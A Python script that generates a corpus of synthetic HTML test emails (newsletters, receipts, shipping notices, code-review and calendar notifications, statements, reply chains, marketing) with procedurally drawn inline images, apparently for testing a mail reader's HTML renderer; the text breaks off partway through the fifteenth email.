#!/usr/bin/env python3
"""Generate 23 synthetic realistic HTML emails (04..26) alongside 01..03 Cerberus MIT templates,
plus manifest.json with full provenance and test metadata."""
import base64, json, os, struct, zlib

OUT = os.path.dirname(os.path.abspath(__file__))

def make_png_b64(w, h, fn):
    raw = bytearray()
    for y in range(h):
        raw.append(0)
        for x in range(w):
            r, g, b, a = fn(x, y, w, h)
            raw.extend((r, g, b, a))
    def chunk(tag, data):
        return struct.pack(">I", len(data)) + tag + data + struct.pack(">I", zlib.crc32(tag + data) & 0xffffffff)
    ihdr = struct.pack(">IIBBBBB", w, h, 8, 6, 0, 0, 0)
    png = b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr) + chunk(b"IDAT", zlib.compress(bytes(raw), 9)) + chunk(b"IEND", b"")
    return base64.b64encode(png).decode("ascii")

# Crisp synthetic inline PNG assets (brand mark, hero banner, product thumbnail, dark-text-on-transparent logo)
IMG_LOGO = "data:image/png;base64," + make_png_b64(120, 32, lambda x, y, w, h: (
    (36, 84, 214, 255) if (x < 28 and 4 <= y < 28 and ((x-14)**2 + (y-16)**2 <= 100))
    else (24, 28, 38, 255) if (38 <= x < 112 and 10 <= y < 22 and ((x // 6) % 2 == 0 or y in (10, 11, 20, 21)))
    else (255, 255, 255, 0)
))

IMG_HERO = "data:image/png;base64," + make_png_b64(240, 90, lambda x, y, w, h: (
    int(22 + (x / w) * 58), int(38 + (y / h) * 65), int(96 + (x / w) * 90), 255
))

IMG_PRODUCT = "data:image/png;base64," + make_png_b64(80, 80, lambda x, y, w, h: (
    (235, 238, 244, 255) if (x < 6 or x >= 74 or y < 6 or y >= 74)
    else (48, 56, 72, 255) if (20 <= x < 60 and 16 <= y < 64)
    else (245, 247, 250, 255)
))

IMG_AVATAR = "data:image/png;base64," + make_png_b64(36, 36, lambda x, y, w, h: (
    (74, 124, 89, 255) if ((x-18)**2 + (y-18)**2 <= 16**2) else (255, 255, 255, 0)
))

# Write raw inline PNG for cid: testing
with open(os.path.join(OUT, "cid-logo.png"), "wb") as f:
    f.write(base64.b64decode(IMG_LOGO.split(",", 1)[1]))

EMAILS = []

def add(filename, category, title, source, html):
    path = os.path.join(OUT, filename)
    with open(path, "w", encoding="utf-8") as f:
        f.write(html)
    EMAILS.append({
        "id": filename.replace(".html", ""),
        "file": filename,
        "category": category,
        "title": title,
        "source": source,
        "bytes": len(html.encode("utf-8")),
    })

# 04: MJML-style compiled newsletter (nested role=presentation tables, 2-col cards, ghost tables)
add("04-mjml-newsletter.html", "table-newsletter", "MJML-compiled multi-section newsletter", "Synthetic (MJML 4 compiled output pattern)", f"""<!doctype html>
<html xmlns="http://www.w3.org/1999/xhtml">
<head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<style type="text/css">
body {{ margin:0; padding:0; background:#f4f5f7; font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Helvetica,Arial,sans-serif; }}
table, td {{ border-collapse:collapse; mso-table-lspace:0pt; mso-table-rspace:0pt; }}
@media only screen and (max-width:480px) {{ .mj-col {{ width:100% !important; display:block !important; }} }}
</style>
</head>
<body style="background-color:#f4f5f7;">
<div style="background-color:#f4f5f7;padding:24px 0;">
<table align="center" border="0" cellpadding="0" cellspacing="0" role="presentation" style="background:#ffffff;width:100%;max-width:600px;margin:0 auto;border-radius:8px;border:1px solid #e5e7eb;">
  <tr>
    <td style="padding:24px 28px 16px;border-bottom:1px solid #eef0f3;">
      <table width="100%" border="0" cellpadding="0" cellspacing="0" role="presentation">
        <tr>
          <td align="left"><img src="{IMG_LOGO}" width="120" height="32" alt="Meridian Weekly" style="display:block;border:0;"></td>
          <td align="right" style="font-size:12px;color:#6b7280;">Issue #142 · Nov 25, 2026</td>
        </tr>
      </table>
    </td>
  </tr>
  <tr>
    <td style="padding:0;">
      <img src="{IMG_HERO}" width="600" height="225" alt="Lead illustration" style="display:block;width:100%;height:auto;border:0;">
    </td>
  </tr>
  <tr>
    <td style="padding:24px 28px 12px;">
      <div style="font-size:11px;font-weight:700;letter-spacing:0.08em;text-transform:uppercase;color:#2563eb;margin-bottom:6px;">Systems &amp; Craft</div>
      <h1 style="margin:0 0 10px;font-size:24px;line-height:1.25;color:#111827;">Why Small Local-First Clients Win on Latency</h1>
      <p style="margin:0 0 16px;font-size:15px;line-height:1.6;color:#374151;">Every round trip to a remote cache adds 40–180 ms of jitter. Keeping an indexed SQLite replica on device lets triage actions finish in a single 120 Hz frame while sync reconciles in the background.</p>
      <table border="0" cellpadding="0" cellspacing="0" role="presentation">
        <tr><td bgcolor="#2563eb" style="border-radius:6px;"><a href="https://example.test/issue-142" style="display:inline-block;padding:10px 18px;font-size:14px;font-weight:600;color:#ffffff;text-decoration:none;">Read the essay →</a></td></tr>
      </table>
    </td>
  </tr>
  <tr>
    <td style="padding:16px 28px 24px;">
      <table width="100%" border="0" cellpadding="0" cellspacing="0" role="presentation">
        <tr>
          <td class="mj-col" width="48%" valign="top" style="padding:14px;background:#f9fafb;border:1px solid #e5e7eb;border-radius:6px;">
            <div style="font-size:13px;font-weight:700;color:#111827;margin-bottom:4px;">Storage Engine Notes</div>
            <div style="font-size:13px;line-height:1.5;color:#4b5563;">WAL mode with one writer thread and short reader snapshots eliminates UI contention during backfill.</div>
          </td>
          <td width="4%">&nbsp;</td>
          <td class="mj-col" width="48%" valign="top" style="padding:14px;background:#f9fafb;border:1px solid #e5e7eb;border-radius:6px;">
            <div style="font-size:13px;font-weight:700;color:#111827;margin-bottom:4px;">Layout Benchmarks</div>
            <div style="font-size:13px;line-height:1.5;color:#4b5563;">How virtualized rows hold 0.4 ms frame budgets across 100,000 conversations on desktop.</div>
          </td>
        </tr>
      </table>
    </td>
  </tr>
  <tr>
    <td style="padding:16px 28px;background:#f9fafb;border-top:1px solid #e5e7eb;font-size:12px;color:#6b7280;text-align:center;">
      You are receiving this because you subscribed to Meridian Weekly. <a href="https://example.test/unsub" style="color:#4b5563;">Unsubscribe</a>
    </td>
  </tr>
</table>
</div>
</body>
</html>""")

# 05: SaaS Receipt (Stripe-style)
add("05-receipt-stripe.html", "receipt", "SaaS payment receipt", "Synthetic (Stripe-style receipt layout)", """<!doctype html>
<html><head><meta charset="utf-8"></head>
<body style="margin:0;padding:24px;background:#f6f9fc;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;color:#32325d;">
<table align="center" width="100%" cellpadding="0" cellspacing="0" style="max-width:560px;margin:0 auto;background:#ffffff;border-radius:8px;border:1px solid #e6ebf1;">
  <tr><td style="padding:28px 32px 20px;border-bottom:1px solid #e6ebf1;">
    <div style="font-size:13px;color:#6b7c93;text-transform:uppercase;letter-spacing:0.06em;">Receipt from Northstar Cloud</div>
    <div style="font-size:28px;font-weight:700;color:#1a1f36;margin-top:6px;">$49.00</div>
    <div style="font-size:13px;color:#6b7c93;margin-top:4px;">Paid Nov 25, 2026 · Receipt #2841-9902</div>
  </td></tr>
  <tr><td style="padding:20px 32px;">
    <table width="100%" cellpadding="0" cellspacing="0" style="font-size:14px;">
      <tr><td style="padding:8px 0;color:#6b7c93;">Payment method</td><td align="right" style="padding:8px 0;font-weight:600;color:#1a1f36;">Visa ending in 4242</td></tr>
      <tr><td style="padding:8px 0;color:#6b7c93;">Billing period</td><td align="right" style="padding:8px 0;color:#1a1f36;">Nov 25 – Dec 25, 2026</td></tr>
    </table>
    <div style="margin:18px 0 8px;font-size:12px;font-weight:700;color:#6b7c93;text-transform:uppercase;">Summary</div>
    <table width="100%" cellpadding="0" cellspacing="0" style="font-size:14px;border-top:1px solid #e6ebf1;">
      <tr><td style="padding:10px 0;border-bottom:1px solid #f0f4f8;">Pro Workspace (1 seat)</td><td align="right" style="padding:10px 0;border-bottom:1px solid #f0f4f8;">$45.00</td></tr>
      <tr><td style="padding:10px 0;border-bottom:1px solid #f0f4f8;">Extra build minutes (200 min)</td><td align="right" style="padding:10px 0;border-bottom:1px solid #f0f4f8;">$4.00</td></tr>
      <tr><td style="padding:12px 0;font-weight:700;">Amount paid</td><td align="right" style="padding:12px 0;font-weight:700;">$49.00</td></tr>
    </table>
    <p style="margin:20px 0 0;font-size:13px;color:#6b7c93;">Questions? Reply to this email or <a href="https://example.test/invoice/2841" style="color:#5469d4;">download PDF invoice</a>.</p>
  </td></tr>
</table>
</body></html>""")

# 06: E-commerce order confirmation
add("06-receipt-ecommerce.html", "receipt", "E-commerce order confirmation", "Synthetic (Shopify-style order email)", f"""<!doctype html>
<html><head><meta charset="utf-8"></head>
<body style="margin:0;padding:20px;background:#ffffff;font-family:Helvetica,Arial,sans-serif;color:#222;">
<table align="center" width="100%" cellpadding="0" cellspacing="0" style="max-width:600px;margin:0 auto;">
  <tr><td style="padding-bottom:20px;border-bottom:2px solid #111;">
    <table width="100%"><tr>
      <td style="font-size:20px;font-weight:700;">KESTREL HARDWARE</td>
      <td align="right" style="font-size:13px;color:#666;">ORDER #KH-90412</td>
    </tr></table>
  </td></tr>
  <tr><td style="padding:24px 0 16px;">
    <h2 style="margin:0 0 8px;font-size:22px;">Thanks for your order, Alex!</h2>
    <p style="margin:0;font-size:14px;line-height:1.5;color:#555;">We are preparing your items for shipment. You will receive another notice once the package leaves our Portland warehouse.</p>
  </td></tr>
  <tr><td style="padding:12px 0;border-top:1px solid #e5e5e5;border-bottom:1px solid #e5e5e5;">
    <table width="100%" cellpadding="6" cellspacing="0">
      <tr>
        <td width="88" valign="top"><img src="{IMG_PRODUCT}" width="80" height="80" alt="Mechanical Switch Tester" style="border-radius:4px;border:1px solid #ddd;"></td>
        <td valign="top">
          <div style="font-weight:700;font-size:14px;">Machined Aluminum Desk Stand — Matte Black</div>
          <div style="font-size:13px;color:#666;margin-top:4px;">Qty: 1 · SKU: AL-STAND-BLK</div>
        </td>
        <td width="90" align="right" valign="top" style="font-weight:700;font-size:14px;">$128.00</td>
      </tr>
      <tr>
        <td width="88" valign="top"><img src="{IMG_PRODUCT}" width="80" height="80" alt="Braided USB-C Cable" style="border-radius:4px;border:1px solid #ddd;"></td>
        <td valign="top">
          <div style="font-weight:700;font-size:14px;">Braided USB-C Cable (2 m)</div>
          <div style="font-size:13px;color:#666;margin-top:4px;">Qty: 2 · SKU: USBC-2M</div>
        </td>
        <td width="90" align="right" valign="top" style="font-weight:700;font-size:14px;">$36.00</td>
      </tr>
    </table>
  </td></tr>
  <tr><td style="padding:16px 0;">
    <table width="100%" cellpadding="0" cellspacing="0">
      <tr>
        <td width="50%" valign="top" style="font-size:13px;line-height:1.5;color:#555;">
          <strong style="color:#111;">Shipping address</strong><br>Alex Rivera<br>742 Evergreen Terrace<br>Portland, OR 97205
        </td>
        <td width="50%" valign="top">
          <table width="100%" style="font-size:13px;">
            <tr><td style="padding:3px 0;color:#666;">Subtotal</td><td align="right">$164.00</td></tr>
            <tr><td style="padding:3px 0;color:#666;">Shipping (2-Day)</td><td align="right">$12.00</td></tr>
            <tr><td style="padding:3px 0;color:#666;">Tax</td><td align="right">$0.00</td></tr>
            <tr><td style="padding:8px 0 0;font-weight:700;font-size:15px;border-top:1px solid #ddd;">Total</td><td align="right" style="padding:8px 0 0;font-weight:700;font-size:15px;border-top:1px solid #ddd;">$176.00</td></tr>
          </table>
        </td>
      </tr>
    </table>
  </td></tr>
  <tr><td style="padding-top:12px;">
    <a href="https://example.test/orders/KH-90412" style="display:inline-block;background:#111;color:#fff;text-decoration:none;padding:12px 22px;border-radius:5px;font-size:14px;font-weight:600;">View your order</a>
  </td></tr>
</table>
</body></html>""")

# 07: Shipping notice with table-cell progress bar
add("07-shipping-notice.html", "shipping", "Carrier shipping notice with table progress bar", "Synthetic (UPS/FedEx-style table progress bar)", """<!doctype html>
<html><head><meta charset="utf-8"></head>
<body style="margin:0;padding:16px;background:#f2f3f5;font-family:Arial,Helvetica,sans-serif;">
<table align="center" width="600" cellpadding="0" cellspacing="0" bgcolor="#ffffff" style="width:100%;max-width:600px;margin:0 auto;border:1px solid #d9dce0;">
  <tr><td bgcolor="#1e3a5f" style="padding:18px 24px;color:#ffffff;font-size:18px;font-weight:bold;">PARCEL EXPRESS · Out for Delivery</td></tr>
  <tr><td style="padding:24px;">
    <p style="margin:0 0 6px;font-size:13px;color:#666;">Estimated delivery</p>
    <p style="margin:0 0 18px;font-size:22px;font-weight:bold;color:#111;">Today, Nov 25 by 6:00 PM</p>
    <table width="100%" cellpadding="0" cellspacing="4" border="0">
      <tr>
        <td width="25%" height="8" bgcolor="#16a34a"></td>
        <td width="25%" height="8" bgcolor="#16a34a"></td>
        <td width="25%" height="8" bgcolor="#16a34a"></td>
        <td width="25%" height="8" bgcolor="#e5e7eb"></td>
      </tr>
      <tr style="font-size:11px;color:#555;">
        <td align="center">Label Created</td>
        <td align="center">In Transit</td>
        <td align="center" style="font-weight:bold;color:#16a34a;">Out for Delivery</td>
        <td align="center">Delivered</td>
      </tr>
    </table>
    <table width="100%" cellpadding="8" cellspacing="0" style="margin-top:20px;border:1px solid #e5e7eb;font-size:13px;">
      <tr bgcolor="#f9fafb"><td width="35%" style="font-weight:bold;">Tracking Number</td><td>1Z999AA10123456784</td></tr>
      <tr><td style="font-weight:bold;">Service</td><td>Ground Commercial</td></tr>
      <tr bgcolor="#f9fafb"><td style="font-weight:bold;">Weight</td><td>3.4 lbs</td></tr>
      <tr><td style="font-weight:bold;">Last Scan</td><td>08:14 AM · Portland, OR Local Facility</td></tr>
    </table>
  </td></tr>
</table>
</body></html>""")

# 08: Code host PR review / diff notification
add("08-github-pr-notification.html", "code-notification", "Code-host PR review and diff", "Synthetic (GitHub PR notification style)", f"""<!doctype html>
<html><head><meta charset="utf-8"></head>
<body style="margin:0;padding:16px;background:#ffffff;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Helvetica,Arial,sans-serif;font-size:14px;line-height:1.5;color:#1f2328;">
<div style="max-width:600px;margin:0 auto;">
  <p style="color:#656d76;font-size:12px;margin:0 0 12px;">Reply to this email directly or view it on GitHub.</p>
  <table cellpadding="0" cellspacing="0" style="margin-bottom:12px;">
    <tr>
      <td valign="middle" style="padding-right:8px;"><img src="{IMG_AVATAR}" width="24" height="24" alt="@mchen" style="border-radius:12px;"></td>
      <td valign="middle"><strong>@mchen</strong> commented on <code>crates/inbox-engine/src/read.rs</code> in <a href="https://example.test/pr/418" style="color:#0969da;">anomalyco/inbox#418</a></td>
    </tr>
  </table>
  <pre style="margin:0 0 14px;padding:10px 12px;background:#f6f8fa;border:1px solid #d0d7de;border-radius:6px;font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:12px;overflow-x:auto;line-height:1.45;">@@ -102,7 +102,8 @@ pub(super) fn reader(
-    let (title, total, headers) = store.message_page(&amp;key.account, &amp;key.id, after, 16)?;
<span style="background:#ffebe9;color:#82071e;display:block;">-    let next = if headers.len() == 16 {{ headers.last().map(|h| h.id.clone()) }} else {{ None }};</span><span style="background:#dafbe1;color:#116329;display:block;">+    let (title, total, mut headers) = store.message_page(&amp;key.account, &amp;key.id, after, 17)?;
+    let next = (headers.len() &gt; 16).then(|| {{ headers.truncate(16); headers.last().unwrap().id.clone() }});</span></pre>
  <blockquote style="margin:0 0 14px;padding:4px 12px;border-left:3px solid #d0d7de;color:#57606a;">
    Fetching <code>limit + 1</code> avoids a phantom trailing page when the conversation has an exact multiple of 16 messages.
  </blockquote>
  <p style="margin:0 0 16px;">Good catch — also avoids an extra round-trip on the WAL reader thread when opening a 16-message thread. LGTM once CI is green.</p>
  <p style="font-size:12px;color:#656d76;border-top:1px solid #d8dee4;padding-top:12px;">—<br><a href="https://example.test/pr/418#discussion_r91" style="color:#0969da;">View it on GitHub</a> · <a href="https://example.test/mute" style="color:#656d76;">Unsubscribe</a></p>
</div>
</body></html>""")

# 09: Issue tracker notification (Linear-style modern clean)
add("09-linear-issue-notification.html", "code-notification", "Issue tracker status & comment", "Synthetic (Linear-style notification)", """<!doctype html>
<html><head><meta charset="utf-8"></head>
<body style="margin:0;padding:24px;background:#f7f8f9;font-family:-apple-system,BlinkMacSystemFont,'Inter',sans-serif;color:#1d2025;">
<table align="center" width="100%" cellpadding="0" cellspacing="0" style="max-width:560px;margin:0 auto;background:#ffffff;border:1px solid #e5e7eb;border-radius:10px;">
  <tr><td style="padding:22px 24px;">
    <div style="font-size:12px;color:#6b7280;margin-bottom:8px;">INB-219 · Assigned to you</div>
    <div style="font-size:17px;font-weight:600;color:#111827;margin-bottom:12px;">Render HTML mail inside reader without breaking 50 ms budget</div>
    <div style="margin-bottom:16px;">
      <span style="display:inline-block;padding:2px 8px;border-radius:12px;background:#fef3c7;color:#92400e;font-size:12px;font-weight:600;">In Progress</span>
      <span style="display:inline-block;padding:2px 8px;border-radius:12px;background:#fee2e2;color:#991b1b;font-size:12px;font-weight:600;margin-left:6px;">High Priority</span>
      <span style="display:inline-block;padding:2px 8px;border-radius:12px;background:#e0e7ff;color:#3730a3;font-size:12px;font-weight:600;margin-left:6px;">Desktop</span>
    </div>
    <div style="padding:14px 16px;background:#f9fafb;border-radius:8px;border:1px solid #eceef1;font-size:14px;line-height:1.55;color:#374151;">
      <strong>Sam Patel</strong> wrote:<br>
      Please test both table-heavy marketing mail and dark-mode-hostile HTML. We want zero remote network requests by default and smooth scrolling inside <code>thread_view</code>.
    </div>
    <div style="margin-top:18px;">
      <a href="https://example.test/issue/INB-219" style="display:inline-block;background:#4f46e5;color:#ffffff;padding:8px 16px;border-radius:6px;text-decoration:none;font-size:13px;font-weight:500;">Open INB-219</a>
    </div>
  </td></tr>
</table>
</body></html>""")

# 10: Calendar invitation
add("10-calendar-invite.html", "calendar", "Calendar meeting invitation", "Synthetic (Google Calendar / iCal HTML invite)", """<!doctype html>
<html><head><meta charset="utf-8"></head>
<body style="margin:0;padding:16px;background:#ffffff;font-family:Roboto,Arial,sans-serif;color:#202124;">
<table width="100%" cellpadding="0" cellspacing="0" style="max-width:600px;border:1px solid #dadce0;border-radius:8px;">
  <tr><td style="padding:20px 24px;">
    <table width="100%" cellpadding="0" cellspacing="0">
      <tr>
        <td width="64" valign="top">
          <table width="54" cellpadding="0" cellspacing="0" style="border:1px solid #dadce0;border-radius:6px;text-align:center;">
            <tr><td bgcolor="#1a73e8" style="color:#ffffff;font-size:11px;font-weight:700;padding:3px 0;">NOV</td></tr>
            <tr><td style="font-size:22px;font-weight:700;color:#202124;padding:6px 0;">26</td></tr>
          </table>
        </td>
        <td valign="top" style="padding-left:14px;">
          <div style="font-size:18px;font-weight:500;color:#202124;">HTML Reader Architecture Review</div>
          <div style="font-size:13px;color:#5f6368;margin-top:4px;">Thursday, Nov 26, 2026 · 10:00 – 10:45 AM PST</div>
        </td>
      </tr>
    </table>
    <table width="100%" cellpadding="6" cellspacing="0" style="margin-top:16px;font-size:13px;border-top:1px solid #e8eaed;">
      <tr><td width="90" style="color:#5f6368;vertical-align:top;">Location</td><td>Studio B / <a href="https://example.test/meet/arch-review" style="color:#1a73e8;">Join video call</a></td></tr>
      <tr><td style="color:#5f6368;vertical-align:top;">Organizer</td><td>Jordan Lee &lt;jordan@example.test&gt;</td></tr>
      <tr><td style="color:#5f6368;vertical-align:top;">Guests</td><td>Jordan Lee (Organizer), Alex Rivera, Sam Patel, Morgan Chen</td></tr>
      <tr><td style="color:#5f6368;vertical-align:top;">Agenda</td><td>
        <ol style="margin:0;padding-left:18px;">
          <li>Review 26-email corpus fidelity contact sheets</li>
          <li>Compare memory &amp; first-paint latencies</li>
          <li>Decide primary renderer &amp; fallback path</li>
        </ol>
      </td></tr>
    </table>
    <div style="margin-top:18px;padding-top:14px;border-top:1px solid #e8eaed;">
      <span style="font-size:13px;color:#5f6368;margin-right:10px;">Going?</span>
      <a href="https://example.test/rsvp?a=yes" style="display:inline-block;padding:6px 14px;border:1px solid #1a73e8;background:#1a73e8;color:#fff;border-radius:16px;text-decoration:none;font-size:13px;margin-right:6px;">Yes</a>
      <a href="https://example.test/rsvp?a=maybe" style="display:inline-block;padding:6px 14px;border:1px solid #dadce0;color:#3c4043;border-radius:16px;text-decoration:none;font-size:13px;margin-right:6px;">Maybe</a>
      <a href="https://example.test/rsvp?a=no" style="display:inline-block;padding:6px 14px;border:1px solid #dadce0;color:#3c4043;border-radius:16px;text-decoration:none;font-size:13px;">No</a>
    </div>
  </td></tr>
</table>
</body></html>""")

# 11: Bank / credit card statement with colspan & rowspan
add("11-bank-statement.html", "statement", "Bank statement with colspan/rowspan table", "Synthetic (financial statement table)", """<!doctype html>
<html><head><meta charset="utf-8">
<style>
table.stmt { width:100%; border-collapse:collapse; font-size:13px; }
table.stmt th, table.stmt td { border:1px solid #cbd5e1; padding:7px 10px; }
table.stmt th { background:#f1f5f9; text-align:left; font-weight:600; }
.num { text-align:right; font-variant-numeric:tabular-nums; }
</style>
</head>
<body style="margin:0;padding:20px;background:#f8fafc;font-family:Arial,Helvetica,sans-serif;color:#0f172a;">
<table align="center" width="100%" cellpadding="0" cellspacing="0" style="max-width:600px;margin:0 auto;background:#ffffff;border:1px solid #cbd5e1;">
  <tr><td bgcolor="#0f172a" style="padding:16px 24px;color:#ffffff;">
    <div style="font-size:16px;font-weight:700;">CASCADIA CREDIT UNION</div>
    <div style="font-size:12px;color:#94a3b8;">Monthly Statement Summary · Account •••• 7731</div>
  </td></tr>
  <tr><td style="padding:20px 24px;">
    <table class="stmt">
      <tr><th colspan="4">Period: Oct 26, 2026 – Nov 25, 2026</th></tr>
      <tr><th>Date</th><th>Category</th><th>Description</th><th class="num">Amount</th></tr>
      <tr><td>Nov 02</td><td rowspan="2" valign="top">Utilities</td><td>Pacific Power Electric</td><td class="num">-$118.42</td></tr>
      <tr><td>Nov 04</td><td>Cascade Fiber Internet</td><td class="num">-$79.99</td></tr>
      <tr><td>Nov 12</td><td>Deposit</td><td>Direct Deposit — Payroll</td><td class="num" style="color:#15803d;">+$4,250.00</td></tr>
      <tr><td>Nov 18</td><td>Hardware</td><td>Kestrel Hardware #90412</td><td class="num">-$176.00</td></tr>
      <tr style="background:#f8fafc;font-weight:700;"><td colspan="3">Closing Balance</td><td class="num">$8,412.63</td></tr>
    </table>
    <p style="margin:16px 0 0;font-size:11px;line-height:1.5;color:#64748b;">
      Notice: This automated summary does not include pending authorizations. Never share your PIN or one-time verification code by email. Member NCUA.
    </p>
  </td></tr>
</table>
</body></html>""")

# 12: Utility bill with HTML table bar chart
add("12-utility-bill.html", "statement", "Utility bill with table-cell bar chart", "Synthetic (utility usage report)", """<!doctype html>
<html><head><meta charset="utf-8"></head>
<body style="margin:0;padding:18px;background:#f3f4f6;font-family:Helvetica,Arial,sans-serif;color:#1f2937;">
<table align="center" width="100%" cellpadding="0" cellspacing="0" style="max-width:580px;margin:0 auto;background:#fff;border-radius:8px;border:1px solid #e5e7eb;">
  <tr><td style="padding:22px 24px;border-bottom:1px solid #e5e7eb;">
    <div style="font-size:12px;color:#059669;font-weight:700;text-transform:uppercase;">Pacific Power · AutoPay Scheduled</div>
    <div style="font-size:26px;font-weight:700;margin:6px 0 2px;">$118.42</div>
    <div style="font-size:13px;color:#6b7280;">Due Dec 10, 2026 · 742 kWh used (↓ 8% vs last month)</div>
  </td></tr>
  <tr><td style="padding:20px 24px;">
    <div style="font-size:13px;font-weight:700;margin-bottom:12px;">6-Month Electricity Usage (kWh)</div>
    <table width="100%" cellpadding="4" cellspacing="0" style="font-size:12px;">
      <tr><td width="48">Jun</td><td><table width="58%" cellpadding="0" cellspacing="0"><tr><td height="14" bgcolor="#93c5fd"></td></tr></table></td><td width="48" align="right">580</td></tr>
      <tr><td>Jul</td><td><table width="74%" cellpadding="0" cellspacing="0"><tr><td height="14" bgcolor="#60a5fa"></td></tr></table></td><td align="right">740</td></tr>
      <tr><td>Aug</td><td><table width="88%" cellpadding="0" cellspacing="0"><tr><td height="14" bgcolor="#3b82f6"></td></tr></table></td><td align="right">880</td></tr>
      <tr><td>Sep</td><td><table width="79%" cellpadding="0" cellspacing="0"><tr><td height="14" bgcolor="#60a5fa"></td></tr></table></td><td align="right">790</td></tr>
      <tr><td>Oct</td><td><table width="81%" cellpadding="0" cellspacing="0"><tr><td height="14" bgcolor="#60a5fa"></td></tr></table></td><td align="right">808</td></tr>
      <tr><td><strong>Nov</strong></td><td><table width="74%" cellpadding="0" cellspacing="0"><tr><td height="14" bgcolor="#059669"></td></tr></table></td><td align="right"><strong>742</strong></td></tr>
    </table>
  </td></tr>
</table>
</body></html>""")

# 13: Plain conversational reply with nested Gmail-style blockquotes
add("13-plain-reply-quoted.html", "reply-quoted", "Gmail-style nested reply thread", "Synthetic (Gmail HTML reply markup)", """<!doctype html>
<html><head><meta charset="utf-8"></head>
<body style="font-family:Arial,Helvetica,sans-serif;font-size:14px;line-height:1.5;color:#222;">
<div dir="ltr">
  <div>Sounds good — let's keep remote images off by default and show a subtle banner only when the message actually referenced blocked remote URLs.</div>
  <div><br></div>
  <div>One small detail: inline <b>cid:</b> attachments (like pasted screenshots) should still render immediately because they are already on device.</div>
  <div><br></div>
  <div>Best,<br>Dana<br><span style="color:#666;font-size:12px;">Staff Engineer · <a href="https://example.test">example.test</a></span></div>
</div>
<br>
<div class="gmail_quote">
  <div dir="ltr" class="gmail_attr">On Tue, Nov 24, 2026 at 4:12 PM Alex Rivera &lt;<a href="mailto:alex@example.test">alex@example.test</a>&gt; wrote:<br></div>
  <blockquote class="gmail_quote" style="margin:0 0 0 .8ex;border-left:1px solid #ccc;padding-left:1ex;">
    <div dir="ltr">Agree on strict default-deny for remote content. Should we whitelist by sender address or by domain?</div>
    <br>
    <div class="gmail_quote">
      <div dir="ltr" class="gmail_attr">On Tue, Nov 24, 2026 at 2:05 PM Sam Patel &lt;<a href="mailto:sam@example.test">sam@example.test</a>&gt; wrote:<br></div>
      <blockquote class="gmail_quote" style="margin:0 0 0 .8ex;border-left:1px solid #ccc;padding-left:1ex;">
        <div dir="ltr">Per-sender allow is much safer than per-domain (otherwise allowing one sender on gmail.com allows every tracker on gmail.com).</div>
      </blockquote>
    </div>
  </blockquote>
</div>
</body></html>""")

# 14: Outlook-style reply with MsoNormal, <o:p>, <font>
add("14-outlook-reply-chain.html", "reply-quoted", "Outlook-style reply with MsoNormal & font tags", "Synthetic (Outlook HTML reply markup)", """<html xmlns:o="urn:schemas-microsoft-com:office:office" xmlns="http://www.w3.org/TR/REC-html40">
<head><meta charset="utf-8">
<style>
p.MsoNormal, li.MsoNormal, div.MsoNormal { margin:0; font-size:11.0pt; font-family:"Calibri",sans-serif; color:#1F497D; }
</style>
</head>
<body lang="EN-US" link="#0563C1" vlink="#954F72">
<div class="WordSection1">
  <p class="MsoNormal">Hi team,<o:p></o:p></p>
  <p class="MsoNormal">&nbsp;<o:p></o:p></p>
  <p class="MsoNormal">Approved for the Q4 hardware budget. Please send the signed PO to <a href="mailto:finance@example.test">finance@example.test</a> by Friday.<o:p></o:p></p>
  <p class="MsoNormal">&nbsp;<o:p></o:p></p>
  <p class="MsoNormal"><font face="Calibri" size="2" color="#595959"><b>Morgan Vance</b> | Operations Director</font><o:p></o:p></p>
  <div style="border:none;border-top:solid #E1E1E1 1.0pt;padding:3.0pt 0in 0in 0in;margin-top:14pt;">
    <p class="MsoNormal" style="color:#000000;"><b>From:</b> Alex Rivera &lt;alex@example.test&gt;<br>
    <b>Sent:</b> Tuesday, November 24, 2026 11:20 AM<br>
    <b>To:</b> Morgan Vance &lt;morgan@example.test&gt;<br>
    <b>Subject:</b> RE: Q4 Test Hardware PO</p>
  </div>
  <p class="MsoNormal" style="color:#000000;margin-top:8pt;">Attached is the quote for two Linux test boxes and one Windows ARM laptop for cross-platform rendering verification.<o:p></o:p></p>
</div>
</body></html>""")

# 15: Heavy inline-CSS marketing blast (3-column pricing table, badges, nested cards)
add("15-marketing-heavy-inline.html", "marketing", "Heavy inline-CSS 3-column promo blast", "Synthetic (SaaS marketing campaign)", f"""<!doctype html>
<html><head><meta charset="utf-8"></head>
<body style="margin:0;padding:0;background:#0b1020;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;">
<table width="100%" cellpadding="0" cellspacing="0" bgcolor="#0b1020">
  <tr><td align="center" style="padding:24px 12px;">
    <table width="600" cellpadding="0" cellspacing="0" style="width:100%;max-width:600px;background:#111827;border-radius:14px;overflow:hidden;border:1px solid #1f2937;">
      <tr><td style="padding:36px 28px;text-align:center;background:linear-gradient(135deg,#1e3a8a 0%,#312e81 50%,#4c1d95 100%);">
        <div style="display:inline-block;padding:4px 12px;border-radius:999px;background:rgba(255,255,255,0.16);color:#e0e7ff;font-size:11px;font-weight:700;letter-spacing:0.08em;text-transform:uppercase;margin-bottom:12px;">Annual Release 2026</div>
        <h1 style="margin:0 0 10px;font-size:28px;line-height:1.2;color:#ffffff;">Ship Faster With Zero Cold Starts</h1>
        <p style="margin:0 0 22px;font-size:15px;line-height:1.5;color:#c7d2fe;">Edge workers, global KV, and native profiling — now 40% cheaper for teams.</p>
        <a href="https://example.test/promo" style="display:inline-block;padding:12px 26px;background:#f59e0b;color:#111827;font-weight:700;font-size:14px;border-radius:8px;text-decoration:none;">Claim 30% Off →</a>
      </td></tr>
      <tr><td style="padding:24px 20px;">
        <table width="100%" cellpadding="0" cellspacing="8" border="0">
          <tr>
            <td width="33%" valign="top" style="background:#1f2937;border:1px solid #374151;border-radius:8px;padding:14px;color:#f9fafb;">
              <div style="font-size:12px;color:#9ca3af;font-weight:600;">STARTER</div>
              <div style="font-size:22px;font-weight:700;margin:6px 0;">$9<span style="font-size:12px;font-weight:400;color:#9ca3af;">/mo</span></div>
              <div style="font-size:12px;line-height:1.5;color:#d1d5db;">• 5M requests<br>• 10 GB storage<br>• Email support</div>
            </td>
